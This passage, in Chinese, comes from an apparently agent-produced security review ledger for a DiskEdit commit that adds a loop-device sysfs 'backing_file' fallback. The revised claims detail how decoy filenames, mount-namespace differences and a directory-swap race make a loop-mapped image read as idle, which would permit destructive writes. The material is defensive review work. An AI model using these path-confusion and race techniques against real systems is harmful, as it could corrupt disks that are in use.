loop（跨命名空间原始字节未动态读取，仍属静态内核源码核对范围）。"}
```
### 第 62 条 · claim.revise · claim · C-019
- 更正理由：冷读指出 falsifier 括注把 1769-1773 文案断言当成 Status 分支不读 sysfs 的证明，与 C-008 变异 B 直接矛盾；拆清两个不变量
- 当时完整旧值：
```json
{"id":"C-019","falsifier":"若生产代码把 `LoopBackingError::Status` 也送入 `observe_backing` 回退（例如 `ENXIO` 以外错误也去读 `backing_file` 并跳过），1746-1788 测试会因原因字符串或 `Idle` 断言而失败（C-008 已验证另一处分支变异未被测试捕获，但 Status 分支本身有 1769-1773 断言钉住）。"}
```
### 第 63 条 · claim.revise · claim · C-007
- 更正理由：冷读指出 d_path 不输出中间 symlink 分量，T4 中间 symlink 字符串夹具不能单独证明内核向量；明确其为用户态重开演示，M3 主张由 occ_plain 纯路径对照、d_path 源码推导与 testimony 支撑
- 当时完整旧值：
```json
{"id":"C-007","statement":"事实 → 影响：\n事实：本提交在 loop 节点打不开时把非空 sysfs `backing_file` 交给 `observe_backing_path_identity`，以 `O_NOFOLLOW|O_NONBLOCK` 打开字符串路径、`fstat` 取身份、检查 `path_chain_manipulability` 后再 `lstat` 与句柄比对（occupancy.rs:492-542），并在 `classify_unopenable_loop_backing` 中只要 `replaceable == NonReplaceable` 就把解析出的 `(dev,ino)` 当作可排除 loop 的 `Identity`（loop_backing.rs:118-119），最终对 `Identity(D) != target(T)` 在 occupancy.rs:709-712 `continue` 跳过 loop。内核侧 `loop/backing_file` 并不是绑定时冻结的内核 inode 凭据：它在每次读取时由 `loop_attr_backing_file_show` 在 `lo_lock` 内对 `lo->lo_backing_file` 调 `file_path` 并把结果原样复制后追加一个 `'\\n'`（linux-loop.c:685-704），`file_path` 调的是 `d_path`（linux-open.c:1072-1075）。因此下面的身份错配均落在本次新增的跳过通道里，而基线对非空 `backing_file` 一律 `Unknown`（本次新引入）。\n\n四个独立机制（主审均在干净源码副本、真实生产 `observe_sysfs_backing`/`observe_backing_path_identity`/`image_occupancy_source` 上实测；独立复核指出原脚本 Stage 0 先断言 `obs` 导致 `occ` 未求值后，主审已把脚本重排为“先计算并打印 `occ`、再断言 `occ` 非 Idle、最后断言 `obs`”，并亲自重跑确认 Stage 0 的 `Idle` 为求值后输出）：\n- M1 尾部换行多剥（用户态从真实 `observe_sysfs_backing` 起已实测，euid=1000 普通 uid/gid，无 C-002 凭据问题，`NonReplaceable` 字面值真）：loop 实际绑定文件 `img\\n`（inode T），内核 `file_path` 输出含文件名末尾换行的 `/.../img\\n` 再追加一个换行，原始文本为 `.../img\\n\\n`；第 502 行 `trim_end_matches('\\n')` 全部剥掉变成 `/.../img`。同目录 root 0755 链下存在不同 inode 普通文件 `img`（D），open/fstat/lstat 与 NonReplaceable 全部自洽落到 D，跳过 loop 后非 btrfs 目标返回 `Idle`。安全断言在 Stage 0 退出码 101 RED；仅改 `strip_suffix('\\n')` 后恢复真实 `img\\n` 路径，返回 `Used`（Stage 1 GREEN）。文件名末尾换行是内核未转义的原始文件名字节（loop.c:698-701 + d_path 原样拼名）。\n- M2 ` (deleted)` 字面歧义（已实测，含本机 5.15.120 内核 `d_path` 输出实证）：内核 `d_path.c:255-256` 注释明确写 `\" (deleted)\"` 后缀 `Note that this is ambiguous`，287-288 行对 `d_unlinked` dentry 拼 11 字节字面后缀。loop 绑定后原目录项 `foo` 被 unlink，但 inode T 经另一硬链接 `alias` 或已打开句柄仍是目标且仍被 loop 绑定；若同目录（对读者 euid=1000 不可操纵）存在字面文件名为 `foo (deleted)` 的普通文件 D，`backing_file` 文本 `/dir/foo (deleted)\\n` 被原样当路径重开，打开的是 D 而不是 T，Path 与 `File(handle)`（对应 `occupancy_attached_to` 句柄复核来源）两种 source 均在占用断言前实测求值并返回 `Idle`（重排脚本日志 `[OBS] (deleted) image_occupancy_source Path = Idle` 与 `File(handle...) = Idle`）；本机 5.15.120 打开普通文件 unlink 后 `readlink(/proc/self/fd/<fd>)` 实测返回精确后缀 ` (deleted)`，且对 `readlink` 返回路径做 `symlink_metadata` 得到的是字面诱饵文件 inode 而非 fd inode。剥掉 ` (deleted)` 再重开也不安全（原位置可能已重建新 inode）。\n- M3 `d_path` 路径字符串与读者命名空间/挂载栈差异（内核半段为 v6.12 一手源码静态推导，未在本机动态读 loop sysfs 原始字节；用户态路径解析半段已实测 Idle）：`d_path` 用读者 `current->fs->root`（d_path.c:286）做终点，`__prepend_path` 到达外部 mount namespace 根返回 1（123 行）、到达 detached/匿名挂载返回 2（125 行）；`prepend_path` 只对 `error==3` 清空缓冲（189-190 行）而 `d_path` 在第 291 行**忽略返回值**（区别于 `__d_path` 在 222 行检查 `>0` 返回 NULL），于是跨命名空间根/chroot/`MNT_DETACH` 可能输出保留的部分绝对路径。同命名空间下，`__prepend_path` 沿文件自身 `f_path.mnt` 的 `mnt_parent`/`mnt_mountpoint` 回溯（110-118 行），对后来叠在同一挂载点上方的覆盖挂载无感知，字符串仍是被覆盖路径；而用户态 `open`/`metadata`/`access`/`symlink_metadata` 全部穿透栈顶覆盖挂载落到覆盖层 D。`O_NOFOLLOW` 与 `is_symlink()` 也只挡末段符号链接（519、531-534），中间目录 symlink 在用户态半段实测可穿透并返回 `IdentityResolved(... NonReplaceable)` 与 `Idle`。给定“内核字符串指向读者命名空间 D”时，`image_occupancy_source` 用户态半段（纯外来路径与中间 symlink 两例）在主审重排脚本 Stage 0 中于占用断言前实测求值均为 `Idle` 并触发非 Idle 断言 RED（重排日志 `[OBS] foreign-path/intermediate-symlink occupancy = Idle` 与 `plain foreign/overmount decoy string ... occupancy = Idle`）；此处 `backing_file` 文本为按 `d_path` 推导构造的替身字符串，跨 PID 命名空间真实 loop sysfs 原始字节未在本机动态读取。\n- M4 第三方目录属主在检查内部窗口换名（确定性无概率栅栏复现）：`NonReplaceable` 只证明**当前 euid** 对目录不可写（550、575-578），不能阻止目录的属主（另一个普通非 root 用户）在 `read_to_string`（493）与 `opts.open`（520）之间改目录项。主审用两个 FIFO 同步两个独立进程：目录 `d` 属主 uid=500、mode 0755，DiskEdit 子进程普通 uid/euid=1000、gid=1000、无能力，`access(W_OK)` 实测 -1 且 `path_chain_manipulability` 确为 `NonReplaceable`；无交换对照调用真实 `observe_sysfs_backing` 返回 `Used`；另一个独立 uid=500 属主进程在读完 `backing_file` 文本后收到信号执行一次 `renameat2(RENAME_EXCHANGE)`，DiskEdit 随后执行真实 trim 与 `observe_backing_path_identity`，结果 `image_occupancy_source` 返回 **`Idle`**（安全断言 RED，exit 101）。同一循环仍绑定原 inode T 从未解绑。仅加 `AT_EACCESS` 后仍 `Idle`（证明与 C-002 的 access 凭据错配独立）；仅取消非目标回退身份跳过（恢复原版 `access`）后变为 `Unknown` 且对照仍 `Used`（GREEN，exit 0）。\n\n影响：以上每条中 loop 都在检查前已绑定 T、检查全程和返回后仍绑定 T；一旦其它 loop 也未占用且 swap/btrfs 无占用证据，occupancy.rs:791 落到 833 返回 `Occupancy::Idle`。`UsageReading` 与 `admit_whole_occupancy` 对 `Idle` 放行，`verify_occupancy` 在快照同为 `Idle` 时通过，使对仍被 loop 映射的镜像执行写表、移动/收缩或 mkfs 破坏成为可能（内核与外部消费者仍在按旧视图读写同一 inode，可能超出恢复记录 pre-image 可撤销范围）。不可逆：会。这违反的是检查时点对既有绑定的事实判定，不是文档豁免的“检查后新创建 loop”。各子机制前提不同：M1 需文件名末尾换行与前缀同名文件并存；M2 需原 dentry unlink 与字面 ` (deleted)` 文件并存；M3 需命名空间/根/覆盖挂载差异；M4 需第三方目录属主并发换名（其是否被并发边界整体豁免存在解释空间，但 M1、M2 无需任何并发即可触发）。已加载 adversarial 与 verification 册并做了放行/拒绝两侧与修复变异对照。"}
```
### 第 64 条 · claim.revise · claim · C-027
- 更正理由：冷读发现上次拆分含 && 的命令时误把 cargo check run 证据项一并删掉，补回三条逐目标独立实测 exit 0 的 run 证据
- 当时完整旧值：
```json
{"id":"C-027","evidence":[{"type":"read","path":"crates/core/src/policy/mod.rs","line":4,"quote":"pub mod loop_backing;"},{"type":"run","command":"cargo clippy --offline --workspace --target x86_64-unknown-linux-musl --all-targets --all-features -- -D warnings","exit":101,"summary":"clippy 1.92.0 报 4 处既有 lint：occupancy.rs:372,373,374 unnecessary_cast（不在本提交 diff 行内）与 filesystem/mod.rs:1813 drop_non_drop；无新增 cfg/导入/类型错误。"},{"type":"run","command":"cargo clippy --offline --workspace --target x86_64-pc-windows-msvc --all-targets --all-features -- -D warnings","exit":101,"summary":"实测 exit 101：仅 filesystem/mod.rs:1813 drop_non_drop 与未改文件 tests/process_surface.rs:58,90 布尔简化；无本提交 diff 行或 cfg 编译错误。"},{"type":"run","command":"cargo clippy --offline --workspace --target aarch64-apple-darwin --all-targets --all-features -- -D warnings","exit":101,"summary":"实测 exit 101：仅 filesystem/mod.rs:1813 drop_non_drop；无本提交 diff 行或 cfg 编译错误。"}]}
```
### 第 65 条 · claim.revise · claim · C-024
- 更正理由：回应冷读 en:35/zh:35 分支顺序点：补入 classify 目标匹配短路优先于祖先 Unknown 表述的边界与 C-028 EROFS 分支事实
- 当时完整旧值：
```json
{"id":"C-024","statement":"中文占用边界段（`docs/zh/internals.md:33-35`）的适用边界：本段新增的回退规则句（“只有 loop 节点本身无法打开……”起至“与目标身份一致即判定该 loop 绑定本目标”止）与英文 `docs/en/internals.md:35` 对应句的规则顺序与分支语义一一对应（非 `ENXIO` 状态错误 `Unknown` 且不查 sysfs；可读空 `backing_file` 证未绑定；绝对路径 + 末段 `O_NOFOLLOW` + 句柄 `fstat` 取身份；目录链可操纵性判据；不同身份且链不可操纵才排除 loop）。边界：该段声称“内核 `access(W_OK)`（含 ACL）判本进程可写”即代表现进程可写，未指明 `access` 使用 real uid/gid 且不受有效能力修正（实现 occupancy.rs:565 正是 `libc::access`，C-002 已实测 ruid/gid 与 euid 不一致时误判 `NonReplaceable`）；同时“身份取自该句柄的 `fstat`”后面紧接的“已核实身份”未说明是重开路径的句柄而非内核 loop backing 句柄（C-007）。此外本行基线继承的“遍历每个可读的挂载命名空间”等旧表述存在失真（C-010，非本提交新引入）。因此本段文字陈述的是规则设计意图，不能当作实现已满足该安全契约的证据。"}
```
### 第 66 条 · claim.revise · claim · C-013
- 更正理由：冷读指出 C-013 counter 把 EROFS 一并归入 C-002 的凭据错配解释；拆分为 C-002（EACCES 凭据）与 C-028（EROFS 只读挂载标志）两条独立机制
- 当时完整旧值：
```json
{"id":"C-013","counter":"最强反方：纯函数把 `AncestorAccess::Error` 映射为 `None` 是对的，但生产调用方 occupancy.rs:565-574 把 `libc::access` 返回的 `EACCES`/`EROFS`/`EPERM` 都归入 `NotWritable`（而非 `Error`），而 `access` 检查的是 real uid/gid 并清有效能力——这属于调用方喂入错误枚举值的问题（已由 C-002 作为 finding 记录），不否定本纯函数在给定 `AncestorAccess` 输入下的映射正确性。"}
```
### 第 67 条 · candidate.resolve · candidate · CD-006
- 更正理由：主审回源 linux-loop.c 复核锁域与生命周期后维持 dropped（回应冷读指出的锁域细节）：事实核实——sysfs show（690-693 行）持 `lo_lock` 读 `lo->lo_backing_file` 并在锁内调 `file_path` 写入调用方缓冲 `buf`（故 693 行解锁后的 strlen/memmove 读的是 buf 内副本而非内核指针）；写者 `loop_change_fd`（597 行持 `lo_mutex`/global lock，625 行写 `lo_backing_file`，647 行解锁后 `fput(old_file)`）与 `loop_configure`（1090 行写指针早于 1099 `loop_sysfs_init` 与 1107 `lo_state=Lo_bound`）确实不持 `lo_lock`（仅 `__loop_clr_fd` 1144-1147 行持 `lo_lock` 清指针），存在锁域不一致的代码观察。不另立 finding 的理由：触发竞争需要另一主体对 loop 设备持有打开 fd 并执行特权 ioctl `LOOP_CHANGE_FD`（且要求 loop 已绑定且 `LO_FLAGS_READ_ONLY`，604-607 行），具备该能力的主体本就可随时通过 `LOOP_SET_FD`/`LOOP_CONFIGURE` 重映射 loop 承载，属于回退已声明不防的“外部特权主体并发改变映射/检查后变化”前提；对于回退的目标读者（自身打不开 loop 节点的非 root 用户）无法自行触发 `LOOP_CHANGE_FD`。这也不改变 C-007 静态 `d_path` 字符串歧义结论（M1/M2 无并发即成立）。
- 当时完整旧值：
```json
{"id":"CD-006","origin":"独立路 R1 待核线索 L2","summary":"上游 loop.c 中 loop_configure/loop_change_fd 写 lo->lo_backing_file 未见持 lo_lock 而 sysfs show 持 lo_lock 读，是否存在内核侧指针读撕裂窗口。","outcome":"dropped","reason":"内核 loop.c 内部 lo_lock/配置锁指针同步细节属于上游内核并发实现且未获得撕裂复现或 5.15 对应源码对照；已确认的用户态非原子窗口不依赖该假设即可成立，不把额外未证内核竞态另列为本 diff 缺陷。"}
```
### 第 68 条 · review.record · review · RV-003
- 更正理由：review.record
- 当时完整旧值：
```json
{"id":"RV-003","kind":"cold_read","reviewer":"独立冷读上下文（cold-read-1，独立代理）+ 主审逐条回源裁决","target_refs":["C-007","C-008","C-009","C-010","C-013","C-019","C-021","C-024","C-027","C-028","C-015","C-005","CD-005","CD-006","S-001","S-014","S-016","S-018"]}
```
### 第 69 条 · review.record · review · RV-004
- 更正理由：review.record
- 当时完整旧值：
```json
{"id":"RV-004","kind":"source_recheck","reviewer":"主审","target_refs":["C-001","C-002","C-003","C-004","C-005","C-006","C-007","C-008","C-009","C-010","C-011","C-012","C-013","C-014","C-015","C-016","C-017","C-018","C-019","C-020","C-021","C-022","C-023","C-024","C-025","C-026","C-027","C-028","C-029","C-030","C-031","C-032","C-033","C-034","C-035","C-036","C-037","C-038","C-039","C-040"]}
```
### 第 70 条 · unit.amend · unit · A-65777a145d98
- 更正理由：记录独立证伪与冷读均已实际完成后的编制与分工
- 当时完整旧值：
```json
{"question":"提交 b885761 对不可打开 loop 节点引入的 sysfs backing 回退，是否在所有可达权限、路径替换与身份不一致条件下仍保持 DiskEdit 的失败关闭边界，不会把未证实空闲的 backing 误判为空闲，也不会把不可信路径事实升级为可写授权依据？","staffing":"编制：主审（保证横轴、源码一手回源、动态复现与对照、综合裁决）+ 独立发现/证伪路 R1（sysfs backing_file 路径身份映射，独立上下文）+ 独立发现/证伪路 R2（回退入口、凭证/权限、写准入与文档/测试契约，独立上下文）+ 后续独立 falsification 复核与冷读上下文。load 说明：不建 closures 根关闭账（本次只读评审不改对象代码，未实施防复发强制点与历史探针），已核实 finding 以 root_gap 明示根因未在代码中关闭。加载：contract.md、format.md、audit.md、contract/process.md、contract/report.md、diff.md、security.md、adversarial.md、adversarial/known.md、verification.md、code.md、lang/rust.md、robustness.md、docs-config.md、derive.md、state-space.md、root-cause.md。state-space 判断：围绕同一 loop backing 的句柄身份、fstat 身份、sysfs file_path 文本、祖先权限/access 表示分析维度，不另交独立状态地图。docs-config 换仪器：用源码对照、基线快照、全量测试、clippy/fmt/rustdoc 和最小实验核对文档声明。","decider":"用户","first_hand_checked":40,"light_basis":null,"object":{"root":"/workspace","version":"b8857613b939427bb0d5e7e8a06c202cf9d19c14","scope_basis":"精确 diff 基线 0dea665eabac5026f954eac4f5db31b7f4a34483 到 b8857613b939427bb0d5e7e8a06c202cf9d19c14 的 5 个变更文件（开审时工作树干净，无未提交改动），并追踪 loop 占用判定的直接调用方、写入准入消费点、相关内核接口契约与既有测试。","frozen_at":"2026-12-25T13:44:27+08:00","files":{"crates/core/src/policy/loop_backing.rs":"5ab6f99ffc1626b315e9359c356ecf36400c8d9fe3c97269a8a248d569a6baf6","crates/core/src/policy/mod.rs":"c044a3eee93494ea2ef8130a97e49050f26cf3a0ae3cf9299a99effefeeae430","src/platform/linux/occupancy.rs":"8bd559d198131b85c953e8bcad86e2ddc8a2094b51d76ae87b6ff202e238662e","docs/en/internals.md":"311d784449fb4be5e76bddad5f92da9168b41f21879f732adb574dcf4cd014aa","docs/zh/internals.md":"7f65e4f16fb8a38e878029e789b7a05afb2abcfa5b2871ff808b06f4e8dd2988","src/app/decide/admission/usage.rs":"c023d999df808f04340bb579fdfb3c1100da1fada77af67416b16ec20b2f1104","src/app/execute/preflight.rs":"539cd3e9f76885476e046d874dc0e2ac7cc61bd7432bb14f2b212ecafbba8eef","src/app/observe/snapshot.rs":"b3ba4af636bc5aa111f700cfe8406e90cf2196a63e04f055f9b1dc1261cc9411","src/app/observe/resize.rs":"2859e3fb6ffc643ce9d042035798cc9874911c24ac3bfadfadc787203a5f2b53","src/app/decide/command/resize/mod.rs":"fff7356cf0f4706404837557b56562c93c4359ddbca179c16c8be668c1af19e2","src/app/decide/admission/undo.rs":"2fad46cef326548876d3b3f2c5b1f2a4fe8fd21b05d2fc829b8dfdd9a49c3d8a","src/app/observe/new.rs":"a1d20cd7a3f6e9e1206801cdeaeafe9f6ddd43d2e8cd9e5b2cbd8b06646a7189","src/app/observe/edit.rs":"0c02ce3dfc36b02ac9eb8c39983fff4baa1941a1e57237563e552b800b7a7671","src/app/observe/filesystem.rs":"ee414e650c2d79aa9728000429c1afc26b4efcfdf0dee2e6f9f8e9d9d3baa155","src/app/execute/filesystem/resize.rs":"a7e7fa6f4b6ccdef1385adcbe2d284822279f76f2de3b800e309bd6b6accbc7b"}},"first_hand_refs":["C-001","C-002","C-003","C-004","C-005","C-006","C-007","C-008","C-009","C-010","C-011","C-012","C-013","C-014","C-015","C-016","C-017","C-018","C-019","C-020","C-021","C-022","C-023","C-024","C-025","C-026","C-027","C-028","C-029","C-030","C-031","C-032","C-033","C-034","C-035","C-036","C-037","C-038","C-039","C-040"]}
```
### 第 71 条 · assurance.record · assurance · high_risk
- 更正理由：assurance.record
- 当时完整旧值：
```json
{"subject":"high_risk","prev":{"status":"consistent","claim_refs":["C-002","C-004","C-005"],"summary":"高风险对象事前清单（已被 loop 映射的镜像文件、其 LBA 分区表与既有文件系统数据，以及受影响时的恢复记录/写前复核状态）与本轮实测一致：C-002 证明在目标仍被打开句柄（模拟内核 loop backing）持续绑定期间，回退可误报 Idle 并通过整目标写准入与写前复核分类；C-004/C-005 确认只有 Idle 放行、Unknown 在判定和写前均被拒绝。范围限于代码路径与替身内核路径层，未在真实 loop 块设备上跑通写盘破坏链。"}}
```
### 第 72 条 · assurance.record · assurance · failure_mode
- 更正理由：assurance.record
- 当时完整旧值：
```json
{"subject":"failure_mode","prev":{"status":"consistent","claim_refs":["C-002","C-003","C-004"],"summary":"失败模式清单按四类核对——进来的（空/非空/不可读 backing_file、路径身份与目标异同、非 ENXIO ioctl 错误）、当前凭证状态（real 与 effective uid/gid 不一致、附加组/能力、目录属主与 ACL）、执行时序（sysfs 读取、open/fstat、祖先 access 与末次 lstat 之间的目录项交换）、外部环境（loop 节点缺失或权限拒绝、sysfs/procfs 读取失败）。已实测命中 C-002 的凭证状态×时序组合型假阴性；非 ENXIO ioctl 失败返回 Unknown（C-003）符合预期；真实 loop 配置/并发 detach、跨命名空间与跨内核版本矩阵未实测（已列入交接与目标 limits）。"}}
```
### 第 73 条 · assurance.record · assurance · degradation
- 更正理由：assurance.record
- 当时完整旧值：
```json
{"subject":"degradation","prev":{"status":"inconsistent","claim_refs":["C-002","C-003","C-004","C-005"],"summary":"事前安全降级标准：凡不能证明 loop 未绑定或与目标文件不是同一 inode 的情况都必须返回 Occupancy::Unknown 并拒绝写准入，不得以当前路径猜测身份；只有明确证明未绑定、或证明句柄身份与目标无关且绑定关系不被当前可操纵环境改变时才可跳过。实测发现 C-002 使可被有效组写的目录被误判为 NonReplaceable，导致预先已绑定目标的 loop 被排除并返回 Idle（与降级标准不一致）；`AT_EACCESS` 对照恢复为 Unknown/Used 且 Idle=0。非 ENXIO ioctl 失败和 Unknown 写准入两条负向路径符合该标准（C-003～C-005）。"}}
```
### 第 74 条 · goal.amend · goal · G-001
- 更正理由：C-002、C-007、C-028 三条独立实测路径证明回退在特定权限/路径/挂载前提下把已占用或不可排除的 loop 排除并返回 Idle，安全目标被越过
- 当时完整旧值：
```json
{"id":"G-001","proposition":"不可打开 loop 节点的 sysfs backing 回退在不可信路径、符号链接、祖先目录可控、身份不匹配或信息缺失时不会把未知/被占用静默降级为空闲，也不会错误放行后续不可逆写操作。","source":"requested","authority":"preserve","status":"unverified","basis":{"claim_refs":["C-002","C-007","C-009"],"scope_refs":[],"limits":"仅覆盖上述精确基线 diff 及其可达调用链；真实内核 loop 配置与并发攻击窗口若本环境权限不足需单列交接实验。","gap":"尚未完成源码回源、调用链追踪与动态验证。","remedy":"完成逐格阅读、独立证伪复核、现有测试与故障注入/最小复现实验后按证据修订目标状态。"}}
```
### 第 75 条 · goal.amend · goal · G-002
- 更正理由：非回退路径与交叉编译边界有实测支撑保持，但文档一致性与测试门禁证据存在未完全达成的部分，按 limited 如实落账
- 当时完整旧值：
```json
{"id":"G-002","proposition":"本次改动未意外改变非回退路径的既有占用判定契约、错误分类与跨平台编译边界，文档承诺与实现一致。","source":"preserved","authority":"preserve","status":"unverified","basis":{"claim_refs":["C-003","C-004","C-005","C-006","C-008","C-010"],"scope_refs":[],"limits":"非 Linux 平台仅能做静态 cfg 审查与可用的交叉检查，不能声称已在各目标 OS 实机运行。","gap":"尚未核对基线行为、调用方错误处理、文档与测试。","remedy":"对照 git show 基线原文、运行测试与静态检查，并逐处核对中英文契约段落。"}}
```
### 第 76 条 · unit.finish · unit · A-65777a145d98
- 更正理由：unit.finish
- 当时完整旧值：
```json
{"state":"collecting","previousRevision":12}
```

## 停止判据与未验证项
- 账平状态以 audit-check 为准；当前源状态：balanced，尚待读格 无，草稿根 无
- 已关闭根核验记录：
  - （无）
- 未验证项：
  - C-002 · 挂根缺口：根因因果链已定位并通过 `access`→`AT_EACCESS` 单点变异对照复现与归零；但本次为只读评审，对象源码未改，尚未在交付代码实施 `AT_EACCESS`/有效凭证目录句柄判定、补生产入口回归测试并执行根因关闭探针，根因未关闭。
  - C-007 · 挂根缺口：四类路径重开错配共同的根因（把 `file_path` 文本在当前读者命名空间重开的结果加上当前 euid 目录权限当作内核 `lo_backing_file` 绑定身份证明）已由非目标跳过臂的单点移除变异与 `strip_suffix`/非空保守 Unknown 变异对照确认；对象源码未修改，真实 loop 在跨命名空间/detach/覆盖挂载下的内核原始字节补测与代码修复回归未实施，根因未关闭。
  - C-008 · 挂根缺口：测试断言缺口已定位并经两个变异体实测确认，但对象测试代码未修改；缺少注入时序失配与 `observe_backing` 调用次数计数的安全回归测试落地及变异复跑关闭证据。
  - C-028 · 挂根缺口：根因未在代码中关闭：`path_chain_manipulability` 仍将单路径单时点的挂载可写性检查（含 `EROFS` 映射）等同于目录项替换不可变证明，未识别同一目录 inode 其它可写挂载别名的存在；对象源码未修改，真实 loop 的 `backing_file` 在此挂载组合下的端到端原始字符串也未读取验证。
  - S-001 · 非穷尽覆盖（sampled，允许账平，视图照实呈现）
  - S-002 · 非穷尽覆盖（sampled，允许账平，视图照实呈现）
  - S-006 · 非穷尽覆盖（sampled，允许账平，视图照实呈现）
  - S-007 · 非穷尽覆盖（sampled，允许账平，视图照实呈现）
  - S-008 · 非穷尽覆盖（sampled，允许账平，视图照实呈现）
  - S-010 · 非穷尽覆盖（sampled，允许账平，视图照实呈现）
  - S-011 · 非穷尽覆盖（sampled，允许账平，视图照实呈现）
  - S-012 · 非穷尽覆盖（sampled，允许账平，视图照实呈现）
  - S-013 · 非穷尽覆盖（sampled，允许账平，视图照实呈现）
  - S-014 · 非穷尽覆盖（sampled，允许账平，视图照实呈现）
  - S-015 · 非穷尽覆盖（sampled，允许账平，视图照实呈现）
  - S-016 · 非穷尽覆盖（sampled，允许账平，视图照实呈现）
  - S-017 · 非穷尽覆盖（sampled，允许账平，视图照实呈现）
  - S-027 · 非穷尽覆盖（sampled，允许账平，视图照实呈现）
  - CD-005 · 暂缓线索（deferred，允许账平）：尚缺在具备挂载能力且受控隔离的 VM 中读取 5.15/目标内核真实 loop 在 img\n、unlink、跨 mnt ns、chroot、MNT_DETACH、bind 覆盖挂载下 `/sys/.../backing_file` 原始字节并与 LOOP_GET_STATUS64 身份对照；不影响已独立成立的 M1/M2，但决定 M3 内核半段证据等级。（回指目标 G-001）
  - 降级标准清单 · 三清单对照 inconsistent（允许账平）
